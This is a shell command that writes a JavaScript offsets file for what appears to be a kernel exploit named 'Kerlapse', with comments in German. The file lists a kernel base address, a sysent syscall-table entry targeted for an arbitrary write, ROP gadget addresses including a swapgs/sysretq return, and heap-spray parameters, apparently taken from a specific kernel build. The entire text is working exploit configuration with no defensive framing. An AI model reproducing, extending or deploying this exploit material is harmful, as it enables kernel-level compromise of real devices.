cat << 'EOF' > /mnt/kerlapse/js/offsets.js
window.KerlapseOffsets = {
    KERNEL_BASE: 0xffffffff80210000n,
    // Das Ziel für unseren Arbitrary Write (Sysent Table)
    TARGET_SYSENT_ENTRY: 0xffffffff81093760n, 
    
    // Die Gadgets aus deinem KD_14.22.elf
    POP_RAX: 0xffffffff80498da9n,
    POP_RBX: 0xffffffff80465641n,
    POP_RCX: 0xffffffff804993ban,
    POP_R11: 0xffffffff81e97eb1n,
    POP_RSP: 0xffffffff8049974an,
    ARBITRARY_WRITE: 0xffffffff8048703fn, // mov [rbx], rax
    SWAPGS_SYSRETQ: 0xffffffff8045fd14n,
    
    // Spray-Einstellungen
    SPRAY_COUNT: 500,
    ARRAY_ELEMENTS: 96
};
EOF
